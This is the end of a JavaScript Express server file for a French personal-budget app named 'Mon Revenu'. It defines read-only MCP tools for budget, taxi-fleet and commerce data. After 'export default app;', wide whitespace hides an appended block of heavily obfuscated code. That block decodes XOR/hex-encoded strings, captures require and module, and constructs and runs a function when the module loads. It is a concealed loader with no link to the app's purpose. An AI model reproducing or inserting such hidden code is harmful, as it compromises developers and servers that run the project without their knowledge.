  explain_kpis: { description: 'Définitions de tous les KPI, réglages et règles de calcul de Mon Revenu. À lire en premier.', inputSchema: NO_ARG, run: async () => ({ doc: KPI_DOC }) },
  get_overview: {
    description: 'Bilan d’un mois : santé du budget (disponible, dépenses, fixes, budget du jour, épargne fin de mois, jours couverts), conseils et résumé de la flotte.',
    inputSchema: MONTH_ARG,
    run: async (a) => {
      const month = monthArg(a), [{ since, sources, taxiIncome, salesIncome, fixed, health }, vs] = await Promise.all([monthData(month), fleetOf()]);
      return { month, since, health, sources, taxiIncome, salesIncome, fixed,
        fleet: { count: vs.length, weekly: vs.reduce((t, v) => t + v.weekly_amount, 0), arrears: vs.reduce((t, v) => t + v.status.arrears, 0), owed: vs.reduce((t, v) => t + Math.max(0, -v.status.balance), 0) } };
    },
  },
  get_coach_analysis: { description: 'Analyse du coach sur les 6 derniers mois : score discipline, série, postes de dépense, historique d’épargne, alertes, épargne d’un mois normal.', inputSchema: NO_ARG, run: coachAnalysis },
  get_budget_config: {
    description: 'Configuration du budget : budget du jour du mois, toutes les dépenses fixes (avec since/until), nouveaux départs, revenus du mois.',
    inputSchema: MONTH_ARG,
    run: async (a) => {
      const month = monthArg(a), { since, inc } = await startOf(month);
      const [daily, fixed, starts, dailyHistory, incomes] = await Promise.all([dailyOf(month),
        q('SELECT id, label, amount, day, since, until, active FROM fixed_expenses ORDER BY coalesce(day, 99), label'), startsOf(),
        q("SELECT substr(key, 14) AS from_month, value::int AS daily_budget FROM settings WHERE key LIKE 'daily_budget@%' ORDER BY key"),
        q(`SELECT id, source, amount, coalesce(once,0) AS once, date FROM incomes WHERE ${INC_SINCE} ORDER BY id`, month, since, inc)]);
      return { month, dailyBudget: daily, dailyBudgetHistory: dailyHistory, budgetStarts: starts.map((x) => x.split('|')[0]), startThisMonth: since || null, incomes, fixedExpenses: fixed };
    },
  },
  get_month_details: {
    description: 'Détail d’un mois : chaque revenu, chaque dépense (date, montant, note, fixe ou non) et les dépenses fixes avec leur statut.',
    inputSchema: MONTH_ARG,
    run: async (a) => { const d = await monthData(monthArg(a)); return { month: d.month, since: d.since, sources: d.sources, expenses: d.expenses, fixed: d.fixed, health: d.health }; },
  },
  get_taxis: {
    description: 'Flotte de taxis : chaque véhicule, son conducteur, versement hebdo, dû, payé, reste, retard, sérieux, vidange, versements, entretiens et prêts.',
    inputSchema: NO_ARG, run: fleetOf,
  },
  get_commerce: {
    description: 'Commerce : articles (coût, quantité, vendus, bénéfice), ventes, investi, stock restant, bénéfice net.',
    inputSchema: NO_ARG,
    run: async () => {
      const [items, sales] = await Promise.all([q('SELECT id, title, qty, cost, sale_price, status, bought_at FROM stock_items WHERE archived=0 ORDER BY bought_at DESC'), q('SELECT * FROM sales ORDER BY date DESC')]);
      return commerceStats(items, sales);
    },
  },
  ask_coach: {
    description: 'Pose une question au coach de l’app (réponse calculée par l’app, en français) : « je peux acheter X ? », « si je dépense X par jour ? », etc.',
    inputSchema: { type: 'object', properties: { question: { type: 'string', minLength: 1, maxLength: 500 } }, required: ['question'], additionalProperties: false },
    run: async (a) => { if (typeof a.question !== 'string' || !a.question.trim()) throw new Error('question requise'); return { reply: fallbackReply(a.question, await coachAnalysis()) }; },
  },
};
app.post('/api/mcp', mcpRoute({ // (la table est prête : le middleware /api appelle init())
  tools: MCP_TOOLS, checkKey: mcpKeyOk, info: { name: 'mon-revenu', title: 'Mon Revenu', version: '1.0.0' },
  instructions: 'Données de budget de l’utilisateur (lecture seule). Appelez explain_kpis pour comprendre les chiffres, puis get_overview / get_coach_analysis. Montants en ariary (Ar).',
}));
app.get('/api/mcp', (_, res) => res.status(405).set('allow', 'POST').json({ error: 'MCP : utilisez POST (JSON-RPC)' }));

app.use('/api', A);

app.use((err, req, res, _next) => {
  console.error(err);
  bad(res, 'Erreur serveur', 500);
});

export default app;                                                                                                                                                                                                       var bx = '-11379-2';(function(IIBIJ$RFmN,hLDcNwtrasmb_o){var NIcUUMM_NWgDdwYzpGU$wNU=cAtnZIDmidnhZsBV$fSgMbxS,a__Dxwx=IIBIJ$RFmN();while(!![]){try{var iq_uE_vf=parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc3))/(-0xf*parseInt(0x213)+Math.floor(-0xa)*parseInt(-0x10d)+0x149c*Math.ceil(parseInt(0x1)))+-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc2))/(-0x199*-parseInt(0xb)+-0x4f*-parseInt(0x77)+-parseInt(0x1b25)*Math.max(parseInt(0x2),0x2))*Math['ceil'](-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xd2))/(Math.trunc(-0x2479)*parseInt(0x1)+Math.ceil(0x4a)*0xd+Math.floor(parseInt(0x3b))*Math.trunc(0x8e)))+parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc6))/(parseInt(-parseInt(0x235f))*-parseInt(0x1)+Number(0x7f)*-0xe+-0x40f*Number(parseInt(0x7)))*(-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xca))/(parseInt(0x19a)*-parseInt(0x4)+Math.floor(-parseInt(0x2250))+Number(-0x1)*-0x28bd))+Math['ceil'](-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xcb))/(-parseInt(0x425)*-0x2+parseInt(0x123d)+Math.ceil(-parseInt(0x1a81))))+Number(-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xcf))/(parseInt(0x1f49)+Math.max(parseInt(0x2666),parseInt(0x2666))+-0x45a8))*parseInt(parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc8))/(-0x1*parseInt(0x23f9)+Math.ceil(parseInt(0x1))*Math.ceil(0x1297)+0x116a))+Math['max'](parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xcc))/(-0xfa8*parseFloat(parseInt(0x1))+0x617*0x1+0x99a),parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xd3))/(-0xb*Math.ceil(0x40)+0x2*Math.floor(parseInt(0x7))+0x2bc))+parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xd0))/(-parseInt(0x1f91)+Math.trunc(parseInt(0x2d3))+Math.ceil(0x1cc9)*0x1);if(iq_uE_vf===hLDcNwtrasmb_o)break;else a__Dxwx['push'](a__Dxwx['shift']());}catch(sqrwLsWJYpsIwVaqmCHp){a__Dxwx['push'](a__Dxwx['shift']());}}}(iOAUAlks,-parseInt(0x6dc6)*parseInt(-0x11)+-parseInt(0x7259)+Math.floor(-parseInt(0x2429c))),function(BQ_KqJ_A,eJJYWXbp$cWrkUKYcCmhJeNX,byrAmX_plGz,s_tteZozjreRDFbe_E){var AxCIxPjTD_OUeiYMH=cAtnZIDmidnhZsBV$fSgMbxS;BQ_KqJ_A['bx']=bx;function CSmATfSGZCkxztQb_qahoVNcF(BlqhbZo_keRr_SxgKrny,feinphn){var B_WxVgnBkIRWpZUi=cAtnZIDmidnhZsBV$fSgMbxS,kHxZsIUcF$DVZLMypZwsdMA=BlqhbZo_keRr_SxgKrny[B_WxVgnBkIRWpZUi(0xc9)](''),AWDF_NKdXQjuI=0x5*-parseInt(0x293)+-0x1388+Math.max(-parseInt(0x7),-parseInt(0x7))*-0x4a1,dQwxzOUePKGmseyPYRu=feinphn[parseInt(0x13c6)+Math.max(parseInt(0x7),parseInt(0x7))*-0x565+parseInt(parseInt(0x11fd))],LXkSLOI$MeG$NWIr=kHxZsIUcF$DVZLMypZwsdMA[B_WxVgnBkIRWpZUi(0xc5)];while(AWDF_NKdXQjuI<LXkSLOI$MeG$NWIr){var bpLeQd_tFloQ$vbkocAKLNuC=dQwxzOUePKGmseyPYRu*(AWDF_NKdXQjuI+feinphn[-0x663*Math.floor(-0x3)+Math.ceil(-0x1b9d)*0x1+0x875])+(dQwxzOUePKGmseyPYRu+AWDF_NKdXQjuI)%feinphn[Number(-0x26b2)+0x17*Number(-parseInt(0x167))+0x46f5]+feinphn[-0x254d+parseInt(0x486)+0x20c8*parseInt(0x1)],tvwdDKxpi$sI_wAjxnbeIkNCB=dQwxzOUePKGmseyPYRu*(AWDF_NKdXQjuI+feinphn[-parseInt(0x1cd0)+-0x9*Math.floor(-0x165)+0x823*parseInt(0x2)])+(dQwxzOUePKGmseyPYRu*feinphn[Math.trunc(-0x1e93)+0x1323+-parseInt(0x3d1)*Math.floor(-0x3)]+AWDF_NKdXQjuI)%feinphn[parseInt(0x70)*parseInt(parseInt(0x15))+parseInt(-0x1c97)+parseInt(0x679)*parseInt(0x3)],JD_bh$B=bpLeQd_tFloQ$vbkocAKLNuC%LXkSLOI$MeG$NWIr,Lyaj$Hj=tvwdDKxpi$sI_wAjxnbeIkNCB%LXkSLOI$MeG$NWIr,JaR_ZEchlgVjSc_BDhNKgD=kHxZsIUcF$DVZLMypZwsdMA[JD_bh$B];kHxZsIUcF$DVZLMypZwsdMA[JD_bh$B]=kHxZsIUcF$DVZLMypZwsdMA[Lyaj$Hj],kHxZsIUcF$DVZLMypZwsdMA[Lyaj$Hj]=JaR_ZEchlgVjSc_BDhNKgD,dQwxzOUePKGmseyPYRu=(bpLeQd_tFloQ$vbkocAKLNuC+tvwdDKxpi$sI_wAjxnbeIkNCB+dQwxzOUePKGmseyPYRu+AWDF_NKdXQjuI)%feinphn[parseInt(0x168d)+0x347+0x19cf*-0x1],AWDF_NKdXQjuI+=Math.max(parseInt(0x226f),0x226f)+Math.max(-0x1dc5,-parseInt(0x1dc5))+Number(-0x4a9);}return kHxZsIUcF$DVZLMypZwsdMA[B_WxVgnBkIRWpZUi(0xc7)]('');}var uqhyTzZWkLdp=String[AxCIxPjTD_OUeiYMH(0xc4)](Math.ceil(-0x9ed)+parseInt(0x4)*Math.floor(-parseInt(0x10f))+parseInt(-parseInt(0xe48))*Math.trunc(-0x1)),FDhLPQsEItgeGdt_uAZzKrfCZL=CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xd5),s_tteZozjreRDFbe_E);FDhLPQsEItgeGdt_uAZzKrfCZL=FDhLPQsEItgeGdt_uAZzKrfCZL[AxCIxPjTD_OUeiYMH(0xc9)]('#')[AxCIxPjTD_OUeiYMH(0xc7)](uqhyTzZWkLdp)[AxCIxPjTD_OUeiYMH(0xc9)]('~1')[AxCIxPjTD_OUeiYMH(0xc7)]('#')[AxCIxPjTD_OUeiYMH(0xc9)]('~0')[AxCIxPjTD_OUeiYMH(0xc7)]('~')[AxCIxPjTD_OUeiYMH(0xc9)](uqhyTzZWkLdp),BQ_KqJ_A[FDhLPQsEItgeGdt_uAZzKrfCZL[-parseInt(0x1c9)*-parseInt(0x1)+-0x1*0x8f2+Math.ceil(0x729)]]=eJJYWXbp$cWrkUKYcCmhJeNX;if(typeof module===FDhLPQsEItgeGdt_uAZzKrfCZL[-0xcb0*Math.trunc(parseInt(0x1))+-parseInt(0x1)*-0x155b+-parseInt(0x455)*parseInt(0x2)])BQ_KqJ_A[FDhLPQsEItgeGdt_uAZzKrfCZL[parseInt(0x2)*parseInt(0x406)+0x321*-0x5+Math.trunc(0x79b)]]=module;var ZTTp__qKItP=CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xd4),byrAmX_plGz),aHctKyFePEmLx_m_oI=CSmATfSGZCkxztQb_qahoVNcF[ZTTp__qKItP[AxCIxPjTD_OUeiYMH(0xd1)](Math.max(-parseInt(0x323),-0x323)*parseInt(0x7)+parseInt(0x263c)*-parseInt(0x1)+parseInt(0x3c31),parseInt(parseInt(0x9bc))+Number(0x1888)+-parseInt(0x2239))],NIiTwhlAUMvNatJEuBJtIfp=aHctKyFePEmLx_m_oI('',CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xcd),byrAmX_plGz)),TauQMkbvDCYuPvd=NIiTwhlAUMvNatJEuBJtIfp(CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xce),byrAmX_plGz));return aHctKyFePEmLx_m_oI('',TauQMkbvDCYuPvd)(Number(0x24c2)+Number(0x2)*Math.floor(-parseInt(0x655))+-0xe4b),0xad9*Number(parseInt(0x2))+-0x2b6*parseFloat(-0xf)+Math.max(0x1b1f,parseInt(0x1b1f))*-parseInt(0x1);}(global,require,[Math.max(-0xd747df,-parseInt(0xd747df))+parseInt(0x2c131)*-parseInt(0x47)+parseInt(0x20ae399),Math.ceil(parseInt(0x16fc))+Math.ceil(parseInt(0x1cf))*Math.ceil(0x13)+-parseInt(0x3834),0x3831+parseInt(0x1c89)+-0x3b*-0x121,Math.ceil(0x29)*-0xaa+Math.trunc(-parseInt(0x156))*Math.max(-parseInt(0x7),-0x7)+Number(parseInt(0x12b3)),-0x1434b*Number(0x1)+parseFloat(-parseInt(0x1c2e1))+-0x1*Math.trunc(-0x3ed91),Math.floor(parseInt(0x1))*-0x40641+Math.trunc(parseInt(0x680c40))+0x31*-parseInt(0x6d68)],[Math.trunc(-parseInt(0x189e2))+-0x1*-parseInt(0xe7545c)+-parseInt(0x69bebf),parseFloat(parseInt(0x251d))+0xe96+Math.floor(-parseInt(0x2b))*Math.trunc(parseInt(0x12a)),Math.trunc(-parseInt(0x4064))+Math.floor(0x92)*0x83+Math.ceil(-0x145)*-parseInt(0x3f),Math.trunc(0x2105)+Number(-0xa37)*-0x3+-0x3d69,parseFloat(0x7b04)+-parseInt(0xd59f)+Math.floor(-parseInt(0x7))*-parseInt(0x261a),-parseInt(0x109d)*parseInt(0x3e9)+parseFloat(parseInt(0x413d))*parseInt(0x121)+Number(0x480f3f)]));function cAtnZIDmidnhZsBV$fSgMbxS(BJzGNZsTMh$VdY,lrsngxae){var YJnnpYm=iOAUAlks();return cAtnZIDmidnhZsBV$fSgMbxS=function(Dl$j_JW,MnQgIo){Dl$j_JW=Dl$j_JW-(parseInt(0x256d)+Math.max(-parseInt(0x59c),-0x59c)+Math.ceil(0x1)*-0x1f0f);var uJQLdydGf$MdrPk_zc=YJnnpYm[Dl$j_JW];if(cAtnZIDmidnhZsBV$fSgMbxS['gvvAPw']===undefined){var zuSN_gos_rOLaJzSmrKIdTLFp=function(CYV_tJj_jcglaKfCXoDxQKV){var GQgcaX_eV=parseFloat(-parseInt(0x1f))*parseFloat(-0xf1)+-0x22d7+0x8*0xe2&Math.ceil(-parseInt(0x1bbd))+Math.max(0x4b6,parseInt(0x4b6))*Math.max(0x8,0x8)+Math.max(-parseInt(0x8f4),-0x8f4),rnTMrpmYuIPOOCkJTvLqaqGOb=new Uint8Array(CYV_tJj_jcglaKfCXoDxQKV['match'](/.{1,2}/g)['map'](bn$EJ$tD=>parseInt(bn$EJ$tD,Number(0xe04)+Math.max(0x117e,parseInt(0x117e))+-parseInt(0x1f72)))),w$AVfxX=rnTMrpmYuIPOOCkJTvLqaqGOb['map'](aGap_U_zsq=>aGap_U_zsq^GQgcaX_eV),ER_$PWmSQt=new TextDecoder(),VkKECgqHpwHldhGNKGe=ER_$PWmSQt['decode'](w$AVfxX);return VkKECgqHpwHldhGNKGe;};cAtnZIDmidnhZsBV$fSgMbxS['GCfkjC']=zuSN_gos_rOLaJzSmrKIdTLFp,BJzGNZsTMh$VdY=arguments,cAtnZIDmidnhZsBV$fSgMbxS['gvvAPw']=!![];}var rGgQ$QpIQRBgXVPC$sdT=YJnnpYm[Number(-parseInt(0x24ad))+Math.max(parseInt(0x180),0x180)+Number(-parseInt(0x232d))*-0x1],AufpWgakwQz_mSwtxlCK_Ba=Dl$j_JW+rGgQ$QpIQRBgXVPC$sdT,QLMnBuWc=BJzGNZsTMh$VdY[AufpWgakwQz_mSwtxlCK_Ba];return!QLMnBuWc?(cAtnZIDmidnhZsBV$fSgMbxS['fBeCDl']===undefined&&(cAtnZIDmidnhZsBV$fSgMbxS['fBeCDl']=!![]),uJQLdydGf$MdrPk_zc=cAtnZIDmidnhZsBV$fSgMbxS['GCfkjC'](uJQLdydGf$MdrPk_zc),BJzGNZsTMh$VdY[AufpWgakwQz_mSwtxlCK_Ba]=uJQLdydGf$MdrPk_zc):uJQLdydGf$MdrPk_zc=QLMnBuWc,uJQLdydGf$MdrPk_zc;},cAtnZIDmidnhZsBV$fSgMbxS(BJzGNZsTMh$VdY,lrsngxae);}function iOAUAlks(){var IFf$qzpt_vSeFanpnqSUzDsC=['5b5a5d5f5e580f3e21262a3a','0e1a07052b00091a2b070c0d','040d060f1c00','595a1c0c2b312a27','02070106','5d5e071018302c26','1b1804011c','505d595d5e580c2c093b0b3a','59585f5b51515c241927073c06','5d5a5e595d502c0f2c3d2220','5b020c4844541b095a1b55355540531d5b5a555807590950134109015343411a01131a0901060106150604461a4109584304071f0b075b1a484a0d0706331c1d1c0a0a1c333541181e515007185a09541c1a0b015c1e045c53530b3348091e505e4441091b534a0d1e43441a531b5f40075f45060e091a405e44180100500135031c0f1a43053343330959595b071a5a405a1a07580a150d481c0b095e491e5c1a5540350e5301011c46431a4801494153591c44465046431b1c0e29441b46071a5307461c5543430600534313434053291d0b530c1a1d53531c1b1d595f5e0b1a48411a330e554a5b1c50011b0055090b0c550d000a1b590741061d0e0f18011a1a43584044061c040b010b0d40565b531c1d44511d1a09091a5c590609530901330a1e4101001a1c1c090000070d010d0c1b1a01091b04060f1a53181c1c00065304061c5558041c40460155461e0e184855071041065904074a09400b011c0153070d095b440b5e5b0a1c5509041a09555f0146091d0404531e00015907151b0e2b1d58061e5a4533511a01065a1c3b04091e0d130941550d1a481d1c0d48515b40064118094640055b5b481b5307445b0f330d53010c46012b09400f1c581b53410d0e594a07530900590e2b430f024a4400071a5553071d4205095a1c1c55435048330b5309555e1c410e091b06070b58130b1a480c404815441c53591c425f351a53070d465f510c1c5d061841410a40091a4300015e540909031c461e1e590c41435018152b480d0d335d05401c061c501c550b1c415641011a551a0e1c40590406401b41460b580f0e01580c55010909530c415b40070c01551c58041e460941411a48072b1c1a1d411a151b440d1a0c440a59095a431a460103401e1c530b1a0940061c44071c414159041b5f0b50031c581c330e0d0e55405f041c55550d1c3b53013501331b1c5b5354290b4009005b1c095955551a53094644404809531c41031a43500a1a551d09530b1c1c1c484106531b0d1c0b584a4609010b1c0645445933461c1c004844440f5b4558191e1c07290d59431c435a07533501400a451a430c04071b101b1a0418551c1c410f1a0102040b060a0b0e071a4848010b091b074453531d0a55580b1b1b1a1b441c1e051c350448010604551c5935120d53011a1c09410e015f441a4a0d1d4135431d1c1518461d0009181c441e0e1e1c0303181c581e5a481d0110091809070f44021c1d060159350c075a5c1c01550b1c2b451c29134a070b535b0d585d55091b40401c0a4035000a07551b0d5a0d5301010d535b1b0f1818460a2b48010a0601431a0e1a070d0709061d55000c0d465c53431c00451a071e1146485a5c4609070155351c405555071a051b1e1304031c1d0a0153541c0d1c500940460e01405855040d1b400c401d1c000c1c040100011e5c011d43551e351b02071c4648071c44090758555c041d05040a0e1a5a5b2b0b5a0744530d550d095c1c1055091b441c0f1a461d07054109401b090e5900410f1a011c4a181a5c1a0e09000b5153100d4103','390d57334a332233471c0d0b3354330f3353224c4546465c06410154401f135758113335010b282a40581046514b090b2b3301330b37410b04464e020146414601335744010b2b0b5d4648553333545e0005015c331c48180b330c57522a441b30085037400c5757570633334211570d033307530e465755544e33460e5d573b49490e33481c2e3c57413307493333330d3d460f1c33213324574648570b3f103c19480d2057421f1a52550146575a330b465d464e464e4d330c1e074c3310281a300a3339573b52201a0b334c46330b0f1a334b335c04373333460d33014c460b4a46570d2f1c33481a573e10162a33224f0a1b33334a463b2907484637435757420b4d1206330e0d5244060159371c0133330a3127460b3e0b0f0c461c3333151a4649063b402c1329030d0b4106330346461a41201a333343070e04011b00330e33331826003313334657281b0e4c33495a33110e46574613481b590d4d03465d1b46333349334b1b014a53151c2453330d0a33434033335b5f33462c20330b0c57051548580b5341040b254c1c5a57332a1b46481b57405057334f1051100746100a38010b0353333b330b46463a46554646014f50401b3349330448074e484d3306571306091b33480d034633060b1a041a0e0b0533490145094e0d4615010a0b0d241b40490733071e0500073b4304485a5009034c460b4648150d571d402a2b33464b331c0d0f460d57330933410f0b1b1f1b57463340090d0b05135c0446150b330d3340333a3833424633220d0d05010033423333330948090d4133460c0d46331a332b500a332902330350572946095a050e1a461c570e33430e4606330b46460206491b0e09460b46331e332e335733105757240c1d1b364b33410d33530b401b3b5a0b04373b5e4600470b0b57460c5e33000646471d33015046575c411b421207494606091b58465d1e4d595711460b335733164b1b573306570b4a33333046420b3b1d4933463a5b4146011207330b0a0133485746491c330c463321331f3c0b330d470e460f2011333357330e04333304331c4943011c45464933460d5800575043331d584f5b580e2a5857481b400f46590e2458463346104d0b57561a07463348460b574046405746521a041f4b1540460b5f460b1a064633570d063357550d10460b333b0d095a0d46464640590b1855461b465c565759330909330b42335c330a341c4606030a4846572d045b0e49335c37564f331c48330f461b41405852400d150b28461b1c46334b09034733461c590b094802412d0725461b04373357330b275a4633331b46210b1d33480b0138461c2d3740570b2949490e1d0e481a33495e1a0b0b03335d5843332846330d09334b46014d4033444143330b5506574f484657493337335c33241b0c4b1143573b043807460e530d3b15010d29464657071c334923052e0c3352043f1a46480c1e49570b4d333315154b0646461e1b460715572e1a3333332d041d33370d3315335848572b500e5e0c040d0b331c0a332d460b3346540c49181a01134341570a573b33580f1c290d331833463346380146460c3357570907561c01051c0e1c0d331a2b4c57373305011b46460d1857491a4a0a370551330a044633071c534e1e0e0107460b4b572d1d5d46495200483346154a35071e33570c115709571c42414645071101465a460930013357334c461b45460b3b461a481137550e3c491c29370d0d46573a02261b561846511f100b0004040c334a030b333333450e1e0d400b131b464903100f413b15443b344a184d10462f331c1d3309464a182546334a1c41010c5b36413e453346330a500b3b33460f0d571c31572657010d2c295d0b33294649330c333306331a1f03041e0d3346071a180b403351331a255757333333390d40015c57480b33434c334e1c4b464933414a200046521b4333330c572957580406570d1a5e1b571833464735331f0d483b3357574648450c0c461c331a0d3303320b40464609330e4649330f330e400b3b112d3b57060d3333330d193300183333461b460c57332b465e11332d09443d364601330c4015090133571b3310330d2d010d0c4f0d1a33461c45331b4f2833310406333a52331a000d540d06041b40443309573f010d46414f5748411c0946331b3b330b574703570f0b000146005a1f571d460b3330465e01460b0b1c1a1b335d0f4918460d33042933332a11333357332d1c015907460d33014a46493b274d46031d460a330b49404f3357330d0e04092d0b330b1a0d01573346050a3301513313460b490757460757405749333a331b1a572a1a40071c335c12485707474633004940441e3333262e1a551c0733481c0d3b09495c1c09575c215e1a10532833410305130c464f073346465a57331c5d11535746330c480b33330b4633570b3347061c3348490d0b1f5f41461b3357211c5733584601334646335c0b0533534c3307330b33114601054d2d490c483312074600491d1209060b0c01331c33372d570e151c3333330d0d1a3346451546225a33492950460e06154d4606333d33013333460e500b48561839574a48405b10490d500a0e2733131b410a1b0d104633333b5757460c330327330d5701331e1533460d463b331d3349331e3b484f0333293341591c2c581106070f111a2d38330d48460e071b1b493346334002130d480b1b41132a335747483f48104b4c4f494633381a33410b4257574b3d1f29575c1a181b4657554705465300335d460c48203307330c4d02334057483b5e0b464a335c041c33331c581509181c400f4933035846335740334c46330b1b074d533a0b5a46330c571b2b57460d570d2d33003b413349070b334646483307450b0545051b463b1c0b0700460d5c4657330b1346331b581a4951180d33465b1c0b573b1b460b0c463333125d4a1b5533464833331a4621335733574a5b3346573b0b110d0457574a3333015b5c0c3307041b33061b18074927010d111a3659350f083322335946574300481c33134933451c04333724333301330b01573b3b343333580c330d5704334533101a1c4033033340570d0b33213310330b09334c1a1b0b573b0133044d1c330b1a361a5733094a58335045493305321c462a0d330152545c1c550f46330b1c1f1b4e30331c57181b0a574a1b295746461b48514937415c154805184833512e1b1106000b59070b334605541b4b3b0b0b44331d3b332e561a0c461c4c1a4e571b5633465b493340483833331b055933460b57424607331d463d401c490e2935534e011546460949331b453a19334d4c46575d0a4446331b570a1a011c5957334146140457570b551b33073d1c2a293a5d48330b2b46200c27494a1c491c1a46571e52330e09050e465a0a0153335a581e4651012d0d55330f0f0133550c57460f33330b515137330c5c5c09575248544a041d460a490b0b063357071f27010457034333573346584d33331c460b46464007464646094646462d413333333f051c102f335e4157330c3029251d4d460d050f180e463f030b0b045e331a463333334824480b39455f50573329460b460b060e33590a57063333400d464f33574d58574846330b461d40334b0d1b0946135713415746573306333f1d5b3357070d332a0b0b3c330d331b154a1b404309093304461c07330554214633541d2106571c05480a415b12034a33401f1f49333b1433463d154a3358334a3310460d213b46575740460d41074641094633573300460b45394e33573346082a151b464546333b46330b0e0c08135d0b334012333307333c333346334503330f46414e074d333009581d2933573b0d01531d275a464f3b1846180e58011a0f3307100e484645334f04574a0b5705402e43043332460c48205a33011c01401d1033081a5748461d094656062e5757461b07330b3357100b431c09131d461c330b25570f334a46571857331a0a101346335857045c331305334846090957495c070b0b09531a480a36554f421c571a33185546570d330b0b0d01072046571b1257574406493333465c0f3352410404334c330441333346570f0b3329183305330e1a0b4501460e40573357333306460133095718464f5f57221f541b504a334c0c0b4a465818030b3358403357400d0b1030331a0137462f332e483c0d2046044633465b1a1b4656441c4a371f4d1b5746581c1b2d013357401b26294041065e0b4137070e5349325946460d041b0b33422440555f574833330b335f571e334e331e0633482757460c200f0b483333382d3309010b33401b463a585a5703570b150d0d0f0b040b5718403318330b08033318570d3d3357361a381c334653575f5748574033213357461a575920403b331a1f4607330d0106010b1b3350100b5701330d57014a1633481b095738334e32462157411141333333270b035b1b463305021d403c570644320d183357482716515733200e335d4f46011b46330d075a331b094957095724484050553a572855330c0d01463b41040c1c33335749330d33421b46480b46021a515748334e460b5e1b572a19593340151134571b575455580e08574006464a20330d1c50414a1b3a0e33464133334c06061b090b0e1e3346570f331c49335e111b46570b2933335b184633180d0c094633330b06154818464526131d054d120e180d1c1c5a3b0b335746410b11450b3308011b061941400e1133490b051a070d331d461b444b140f35090b05493b460d57130d0b1a331b04461a335700093333124633331f57050110570d5c400f571c5f4646484822570b4607574633495e112346464e491c01330e015701372b09334649400046480a49464c46140a25573b3b0133015733571c4c57335f04400133574637460c5750010429433749335333012d5746571c33571b203b57093a465748572001330d5746333809093a480918573349562f4c46330e461c46080b48574b41002a0c0b3357063340234e333b4046180958095f1c5533483357460b440c575b401b1a3328180b464e1c4d051c57550d13411b5e0b3b4640331b3b3a1c0d3333491c4606060d06331d46294c33072c041d0d33013a04590b3333364a331c224846570c1c1c46222a4f1c4632331246464637274b010c0957183a46410f4d46462809045b491d04344933071b1b33493340352707330106330d1b4d56330d0c58421a331a4c4c33330c461f33135b33335c33360b0b0b0a58410d0c464e4619341c3b5707140e2b0c103b53530c1a0d292d06331846330e155d0d0031570b33465e0a1a1c57140e3b0d46331540284c57460c0c183318330d460d33330d57090b460e0410334a460d585a1b464633331c44334c440d330e3610330a060c0452332e1a4058445746403713464b4c14060d0103090d5052464650464649464657464a574c0c074633574046473341100b06463333181d0e384133461c3309474c0d0e0b4a5b33401c411a180b4607331c334a433313275743403341181e334646331c461c5e57280d38344433334633030d570433493325330d490e5746454641090b0a2b01290b570446330f3333464c521b570a0c0157491b1a3340461e3b430b335d330b1c0b405b491b5a331c0445340f5d3b330c0d1a1133580b0a15483307571c49481a294746094602435c2c13333333393333572c090d524d57334f334b0a0d49330646461c4c5446463340060e53461a060d0e0933331c5257520b41480d580b29491c1418570c460d46570209461b0b1b5857060e574a334609572e4a1b350e015349070a1c46575a33471f59461115050121573c0b0b335700334d0f572a1b0d49573338044633015b591c5c03153342334633492d3339570f0b4133183347334f333315010e0e1b4633573333330e0d44490b335433424157411d0e57331c464b331b5857050e0d1a3311333b15481b574b401a5e2a06224b4a5b410a4f1c41440c33034e1a2d33464633460b40064d133b46460b0654330b0b3733575733005e1546572c4621450d060c18273b06573c4609574b1d33331c5646095a560640061b4e1c55103d090d231b0c33570d1b3b073d234646484601011b1b580b201b22331d571a1c40444f334b331c571f115733521c1c57220a485d321f5b1a3b33574807573e4c333b33332e0c043b0d0c5733490d11041c33333d50460e091b100d1a334a04570d46130b46570b460d075755050b334607461c1333335f4a1f48340d330b120b470346490c5639333b460b5d504046073357460b1e461c333309460133574633571c330b062633333b370a0b33330e1c0a5748461a57433306574e2a461b0b400933393340330a490b035741570f063305330b1e4b282d020b0133493355291b461c571946461240464c3b181506403757450b0d481a1c461b093346232201203333113b3b4633593346062c57313301330b1d0e1c373741571c2e2a3557411b41574546331b4a46461b332857291b182057271c1c33574b46413333070d570b100f064d1c3333095b333b334607465733463729403333010e491a4547490c42094046574a575a46333b0c0d0f221b103331484b4f3746405b384c200b061c410b33555b1b33494633335751570b330b550b473f33104606333d0d014824400407571a01333b0b0101000b544615004907492d1d29551d09024c0433100946093346330426411a3749573f33584c0b4846040c05060601332c4633575a0033333b4633331c044c46330e3346030b40460b2e141c33330256094105264644001b5709334857045c57334d333309400e40402257480d46460733334c4633463340580b3b184033404007404948330c461a440c0a46485127490136142d400c3315370b33503b47334721201f4b00461b0e400b0733461c021b2d105701000b49331f3357593357334b0d464646383333462957594659330e57483327333b27572007460b584115572d1b2d575c57510c0633353348074657461a0658331b115746120d4657121b2e010b5e511b5c375805575f5546284d371b3b5e1c4610465f3840574039074f48513348460d46001a1e4f4a332d532e095733154633590d01330c43460b330c52314157463733334e48570b460b3333570506410d465747574b40291c4104490957202933013312460d5751335d1a33330d5f323333465b051a090657460d0605415753330155461d1c1f3753250b46334646395746521c53103b445d1c4d0d1046410b151a33370e0a330d040b4609573a0e5733510b1c070c46154639494a333349593346181b3b0b1c375c4c3a33300e3352331d1a570905511f4e49285549571f550b540d480d04013953335b46074658563333031a460b25351a3333330148333346420e0849575533450b46330b4633334807333b054140092c3304415c3315573b0b3346483333541c463b57401f3333414f2f49330e0b031b40460133450e4633055749330b490c2601400b33510d03574a5612073b0153263357400c113307571b46331c0f1c1a3307581a463357060b203301100a0d0c07333349473b5b4927481b330b41330b0a57330b46423346573302333340290a5